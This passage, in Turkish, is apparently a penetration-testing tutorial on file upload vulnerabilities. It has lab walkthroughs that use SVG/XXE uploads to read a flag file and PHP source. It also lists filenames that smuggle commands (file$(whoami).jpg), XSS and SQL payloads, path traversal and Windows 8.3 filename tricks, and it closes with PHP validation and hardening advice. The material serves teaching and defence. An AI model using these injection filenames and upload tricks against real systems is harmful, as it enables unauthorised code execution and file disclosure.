Yükleme işlevi dizin geçişine karşı savunmasızsa, dosyaları farklı bir dizine (örn. ../../../etc/passwd) yüklemeyi de deneyebiliriz, bu da sunucunun çökmesine neden olabilir. Savunmasız bir dosya yükleme işlevi aracılığıyla DOS saldırılarının diğer örneklerini aramaya çalışın.

## Makine Çözümü -8

Soru : Yukarıdaki alıştırma, rastgele dosya yüklemelerine karşı güvenli olması gereken bir yükleme işlevi içerir. “/flag.txt” dosyasını okumak için bu bölümde gösterilen saldırılardan birini kullanarak bunu istismar etmeye çalışın

Cevap :

1- İlk olarak yükleme sayfasını incelediğimizde sadece .svg uzantılı dosyaları kabul ettiğini görüyoruz.

2- svg uzantılı bir xml payloadı oluşturalım .

3- Bu payload açıkca görünüyor ki hedef sistemin /etc/passwd dosyasını okumaya amaçlı. Hedef sisteme yükleyelim ve ne olacağını görelim . Ayrıca isteğimizin nasıl gittiğini aşağıda görüyoruz.

4- Payload web sitesine yüklendi fakat hiç bir sonuç elde edemedik .

5- View page soruce’dan kaynak koda bakalım .

6- Payloadımız çalışmış ve ekranda gözükmeyecek şekilde kaynak koda yerleşmiş . Fakat amacımız flag.txt dosyasını okumak olduğundan payloadmızdaki /etc/passwd yerine flag.txt yazalım .

7- Tekrardan aynı şekilde hedef yükleyelim . (İpucu hız acısından burpsuit’de http history kısmını kullabilirsiniz veya en baştan aynı şekilde.)

8- Aynı şekilde upload ettikten sonra bayrağımızı aldık .

## Makine Çözümü 9-

Soru : Uploads dizinini tanımlamak için ‘upload.php’ kaynak kodunu okumaya çalışın ve adını cevap olarak kullanın. (tırnak işaretleri olmadan tam olarak kaynakta bulunduğu gibi yazın)

1- İlk olarak yukarıda bize verilen payloadı ‘upload.php’ ‘ye göre düzenleyelim.

2- Dosyamızı hedef sisteme .svg uzantılı şekilde yükleyelim .

3- Kaynak koda dükkat ettiğimizde base64 kodlu bir kod geldi . Bu bizim upload.php sayfamızın kaynak kodudur.

4- Decode edelim.

5- Cevabımız 2. satırda olan **./images/** ‘dır

## Diğer Upload Attacks

Rastgele dosya yükleme ve sınırlı dosya yükleme saldırılarına ek olarak, bazı web sızma testlerinde veya bug bounty testlerinde kullanışlı olabilecekleri için bahsetmeye değer birkaç teknik ve saldırı daha vardır. Şimdi bu tekniklerden bazılarını ve bunları ne zaman kullanabileceğimizi tartışalım.

## Dosya Adındaki Enjeksiyonlar

Yaygın bir dosya yükleme saldırısı, yüklenen dosya adı için kötü amaçlı bir dize kullanır; bu dize, yüklenen dosya adı sayfada görüntülenirse (yani yansıtılırsa) çalıştırılabilir veya işlenebilir. Dosya adına bir komut enjekte etmeyi deneyebiliriz ve web uygulaması dosya adını bir işletim sistemi komutu içinde kullanırsa, bu bir komut enjeksiyonu saldırısına yol açabilir.

Örneğin, bir dosyaya file$(whoami).jpg veya file\`whoami\`.jpg veya file.jpg|whoami adını verirsek ve web uygulaması yüklenen dosyayı bir işletim sistemi komutuyla (örneğin mv file /tmp) taşımaya çalışırsa, dosya adımız whoami komutunu enjekte eder ve bu komut çalıştırılarak uzaktan kod yürütülmesine neden olur.

Benzer şekilde, dosya adında bir XSS payload’u kullanabiliriz (örn. \<script>alert(window.origin);\</script>), bu da dosya adı hedefe gösterilirse hedefin makinesinde çalıştırılır. Ayrıca dosya adına bir SQL sorgusu enjekte edebiliriz (örn. file’;select+sleep(5); — .jpg), bu da dosya adının bir SQL sorgusunda güvenli olmayan bir şekilde kullanılması durumunda bir SQL enjeksiyonuna yol açabilir.

## Dizin Açıklamasını Yükle

Geri bildirim formu veya gönderim formu gibi bazı dosya yükleme formlarında, yüklediğimiz dosyanın bağlantısına erişimimiz olmayabilir ve yükleme dizinini bilmeyebiliriz. Bu gibi durumlarda, yükleme dizinini aramak için fuzzing kullanabilir veya hatta önceki bölümde gördüğümüz gibi web uygulamalarının kaynak kodunu okuyarak yüklenen dosyaların nerede olduğunu bulmak için diğer güvenlik açıklarını (ör. LFI/XXE) kullanabiliriz.

Yükleme dizinini ifşa etmek için kullanabileceğimiz bir başka yöntem de hata mesajlarını zorlamaktır, çünkü bunlar genellikle daha fazla istismar için yararlı bilgiler ortaya çıkarır. Bu tür hatalara neden olmak için kullanabileceğimiz bir saldırı, zaten var olan bir adla bir dosya yüklemek veya aynı anda iki aynı istek göndermektir. Bu, web sunucusunun dosyayı yazamadığına dair bir hata göstermesine neden olabilir ve bu da uploads dizinini ifşa edebilir. Ayrıca aşırı uzun bir isme sahip (örneğin 5.000 karakter) bir dosya yüklemeyi de deneyebiliriz. Web uygulaması bunu doğru şekilde işlemezse, hata verebilir ve yükleme dizinini ifşa edebilir.

Benzer şekilde, sunucunun hata vermesine ve yükleme dizinini ek yardımcı bilgilerle birlikte ifşa etmesine neden olacak çeşitli başka teknikler de deneyebiliriz.

## Windows’a Özel Saldırılar

Önceki bölümlerde ele aldığımız bazı saldırılarda Windows’a özgü birkaç teknik de kullanabiliriz.

Bu tür saldırılardan biri, genellikle joker karakterler gibi özel kullanımlar için ayrılmış olan (|, \<, >, \* veya ?) gibi ayrılmış karakterleri kullanmaktır. Web uygulaması bu isimleri düzgün bir şekilde sterilize etmez veya tırnak içine almazsa, başka bir dosyaya (mevcut olmayabilir) atıfta bulunabilir ve yükleme dizinini ifşa eden bir hataya neden olabilir. Benzer şekilde, yüklenen dosya adı için (CON, COM1, LPT1 veya NUL) gibi Windows’a ayrılmış adlar kullanabiliriz; bu da web uygulamasının bu ada sahip bir dosya yazmasına izin verilmeyeceği için hataya neden olabilir.

Son olarak, mevcut dosyaların üzerine yazmak veya mevcut olmayan dosyalara atıfta bulunmak için [Windows 8.3 Filename Convention’ı](https://en.wikipedia.org/wiki/8.3_filename) kullanabiliriz. Windows’un eski sürümleri dosya adları için kısa bir uzunlukla sınırlıydı, bu nedenle dosya adını tamamlamak için bir Tilde karakteri (\~) kullanıyorlardı, bunu kendi yararımıza kullanabiliriz.

Örneğin, (hackthebox.txt) adlı bir dosyaya başvurmak için (HAC\~1.TXT) veya (HAC\~2.TXT) kullanabiliriz, burada rakam (HAC) ile başlayan eşleşen dosyaların sırasını temsil eder. Windows hala bu kuralı desteklediğinden, web.conf dosyasının üzerine yazmak için (örneğin WEB\~.CONF) adında bir dosya yazabiliriz. Benzer şekilde, hassas sistem dosyalarının yerini alan bir dosya yazabiliriz. Bu saldırı, hatalar yoluyla bilgi ifşasına neden olmak, back-end sunucusunda DoS’a neden olmak ve hatta özel dosyalara erişmek gibi çeşitli sonuçlara yol açabilir.

## Advanced File Upload Attacks

Bu yazımızda ele aldığımız tüm saldırılara ek olarak, dosya yükleme işlevleriyle kullanılabilecek daha gelişmiş saldırılar da vardır. Bir videoyu kodlamak, bir dosyayı sıkıştırmak veya bir dosyayı yeniden adlandırmak gibi yüklenen bir dosyada gerçekleşen herhangi bir otomatik işlem, güvenli bir şekilde kodlanmamışsa istismar edilebilir.

Yaygın olarak kullanılan bazı kütüphaneler, ffmpeg’de XXE’ye yol açan AVI yükleme güvenlik açığı gibi bu tür güvenlik açıkları için genel açıklara sahip olabilir. Bununla birlikte, özel kod ve özel kütüphanelerle uğraşırken, bu tür güvenlik açıklarını tespit etmek daha gelişmiş bilgi ve teknikler gerektirir, bu da bazı web uygulamalarında gelişmiş bir dosya yükleme güvenlik açığının keşfedilmesine yol açabilir.

Bu yazıda tartışmadığımız başka birçok gelişmiş dosya yükleme güvenlik açığı vardır. Daha gelişmiş dosya yükleme güvenlik açıklarını keşfetmek için bazı hata ödül raporlarını okumaya çalışın.

## Dosya Yükleme Güvenlik Açıklarını Önleme

Bu yazımız boyunca, farklı dosya yükleme güvenlik açıklarından yararlanmanın çeşitli yöntemlerini tartıştık. Katıldığımız herhangi bir sızma testinde veya hata ödüllendirme uygulamasında, belirlenen güvenlik açıklarını gidermek için alınacak eylem noktalarını rapor edebilmeliyiz.

Bu bölümde, dosya yükleme işlevlerimizin güvenli bir şekilde kodlandığından ve istismara karşı güvenli olduğundan emin olmak için neler yapabileceğimizi ve her dosya yükleme güvenlik açığı türü için hangi eylem noktalarını önerebileceğimizi tartışacağız.

## Uzantı Doğrulama

Bu yazımızda ele aldığımız ilk ve en yaygın yükleme güvenlik açığı türü dosya uzantısı doğrulamasıydı. Çoğu web sunucusu ve web uygulaması yürütme özelliklerini ayarlamak için dosya uzantılarını kullanma eğiliminde olduğundan, dosya uzantıları dosyaların ve komut dosyalarının nasıl yürütüleceği konusunda önemli bir rol oynar. Bu nedenle dosya yükleme fonksiyonlarımızın uzantı doğrulamasını güvenli bir şekilde yapabildiğinden emin olmalıyız.

Uzantıları whitelist yapmak her zaman daha güvenli olsa da, daha önce gördüğümüz gibi, izin verilen uzantıları whitelist yaparak ve tehlikeli uzantıları blacklist yaparak her ikisini de kullanmanız önerilir. Bu şekilde, blacklist, whitelist atlanırsa (örn. shell.php.jpg) kötü amaçlı komut dosyalarının yüklenmesini önleyecektir. Aşağıdaki örnekte bunun bir PHP web uygulamasıyla nasıl yapılabileceği gösterilmektedir, ancak aynı kavram diğer framework’lere de uygulanabilir:

```
$fileName = basename($_FILES["uploadFile"]["name"]);
// blacklist test
if (preg_match('/^.+\.ph(p|ps|ar|tml)/', $fileName)) {
    echo "Only images are allowed";
    die();
}
// whitelist test
if (!preg_match('/^.*\.(jpg|jpeg|png|gif)$/', $fileName)) {
    echo "Only images are allowed";
    die();
}
```
Blacklist uzantılarında web uygulamasının uzantının dosya adının herhangi bir yerinde bulunup bulunmadığını kontrol ettiğini, whitelist uzantılarında ise web uygulamasının dosya adının uzantıyla bitip bitmediğini kontrol ettiğini görüyoruz. Ayrıca, hem back-end hem de front-end dosya doğrulaması uygulamalıyız. Front-end doğrulaması kolayca atlanabilse bile, kullanıcıların istenmeyen dosyaları yükleme olasılığını azaltır, böylece potansiyel olarak bir savunma mekanizmasını tetikler ve bize yanlış bir uyarı gönderir.

## İçerik Doğrulama

Bu yazıda öğrendiğimiz gibi, dosya içeriğini de doğrulamamız gerektiğinden uzantı doğrulaması yeterli değildir. Birini diğeri olmadan doğrulayamayız ve her zaman hem dosya uzantısını hem de içeriğini doğrulamalıyız. Ayrıca, her zaman dosya uzantısının dosyanın içeriğiyle eşleştiğinden emin olmalıyız.

Aşağıdaki örnek, whitelisting aracılığıyla dosya uzantısını nasıl doğrulayabileceğimizi ve her ikisinin de beklenen dosya türümüzle eşleşmesini sağlarken hem File Signature hem de HTTP Content-Type başlığını nasıl doğrulayabileceğimizi göstermektedir:

```
$fileName = basename($_FILES["uploadFile"]["name"]);
$contentType = $_FILES['uploadFile']['type'];
$MIMEtype = mime_content_type($_FILES['uploadFile']['tmp_name']);
// whitelist test
if (!preg_match('/^.*\.png$/', $fileName)) {
    echo "Only PNG images are allowed";
    die();
}
// content test
foreach (array($contentType, $MIMEtype) as $type) {
    if (!in_array($type, array('image/png'))) {
        echo "Only SVG images are allowed";
        die();
    }
```
## Yükleme Açıklaması

Yapmaktan kaçınmamız gereken bir diğer şey de yükleme dizinini ifşa etmek veya yüklenen dosyaya doğrudan erişim sağlamaktır. Her zaman uploads dizinini son kullanıcılardan gizlemek ve yüklenen dosyaları yalnızca bir indirme sayfası aracılığıyla indirmelerine izin vermek önerilir.

İstenen dosyayı uploads dizininden almak için bir download.php betiği yazabilir ve ardından dosyayı son kullanıcı için indirebiliriz. Bu şekilde, web uygulaması uploads dizinini gizler ve kullanıcının yüklenen dosyaya doğrudan erişmesini engeller. Bu, kod çalıştırmak için kötü niyetle yüklenmiş bir betiğe erişme olasılığını önemli ölçüde azaltabilir.

Bir indirme sayfası kullanıyorsak, download.php betiğinin yalnızca kullanıcıların sahip olduğu dosyalara erişim izni verdiğinden (yani IDOR/LFI güvenlik açıklarından kaçınmak için) ve kullanıcıların uploads dizinine doğrudan erişiminin olmadığından (yani 403 hatası) emin olmalıyız. Bu, Content-Disposition ve nosniff başlıklarını kullanarak ve doğru bir Content-Type başlığı kullanarak başarılabilir.

Yükleme dizinini kısıtlamanın yanı sıra, yüklenen dosyaların adlarını depolama alanında rastgele hale getirmeli ve “sterilize edilmiş” orijinal adlarını bir veritabanında saklamalıyız. Download.php betiği bir dosyayı indirmesi gerektiğinde, orijinal adını veritabanından alır ve indirme sırasında kullanıcıya sunar. Bu şekilde, kullanıcılar ne upload dizinini ne de yüklenen dosya adını bilecektir. Ayrıca, bir önceki bölümde gördüğümüz gibi, dosya isimlerindeki enjeksiyonlardan kaynaklanan güvenlik açıklarını da önleyebiliriz.

Yapabileceğimiz bir başka şey de yüklenen dosyaları ayrı bir sunucuda veya konteynerde saklamaktır. Bir saldırgan remote code execution elde edebilirse, tüm back-end sunucusunu değil sadece uploads sunucusunu tehlikeye atmış olur. Ayrıca, web sunucuları, PHP’de (open\_basedir) gibi yapılandırmalar kullanılarak web uygulamalarının kısıtlı dizinleri dışındaki dosyalara erişmesini engelleyecek şekilde yapılandırılabilir.

## Daha Fazla Güvenlik

Yukarıdaki ipuçları, kötü amaçlı bir dosyanın yüklenmesi ve bu dosyaya erişilmesi olasılığını önemli ölçüde azaltacaktır. Yukarıdaki önlemlerden herhangi birinin atlanması durumunda back-end sunucusunun tehlikeye atılmamasını sağlamak için birkaç önlem daha alabiliriz.

Ekleyebileceğimiz kritik bir yapılandırma, web uygulaması aracılığıyla sistem komutlarını yürütmek için kullanılabilecek belirli işlevleri devre dışı bırakmaktır. Örneğin, PHP’de bunu yapmak için php.ini’deki disable\_functions yapılandırmasını kullanabilir ve exec, shell\_exec, system, passthru ve diğerleri gibi tehlikeli işlevleri ekleyebiliriz.

Yapmamız gereken bir başka şey de, hassas bilgilerin ifşa edilmesini önlemek için herhangi bir sistem veya sunucu hatasını göstermeyi devre dışı bırakmaktır. Hataları her zaman web uygulaması düzeyinde ele almalı ve dosya adı, yükleme dizini veya ham hatalar gibi hassas veya özel ayrıntıları ifşa etmeden hatayı açıklayan basit hataları yazdırmalıyız.

Son olarak, aşağıda web uygulamalarımız için dikkate almamız gereken birkaç ipucu daha verilmiştir:

- Dosya boyutunu sınırla
- Kullanılan tüm kütüphaneleri güncelleyin
- Yüklenen dosyaları kötü amaçlı yazılım veya kötü amaçlı dizelere karşı tarayın
- İkincil bir koruma katmanı olarak bir Web Uygulaması Güvenlik Duvarı (WAF) kullanın

Bu bölümde tartışılan tüm güvenlik önlemlerini uyguladığımızda, web uygulaması nispeten güvenli olmalı ve yaygın dosya yükleme tehditlerine karşı savunmasız olmamalıdır. Bir web sızma testi gerçekleştirirken, bu noktaları bir kontrol listesi olarak kullanabilir ve kalan boşlukları doldurmaları için geliştiricilere eksik olanları sağlayabiliriz.

**Okuduğunuz için teşekkür ederim .**
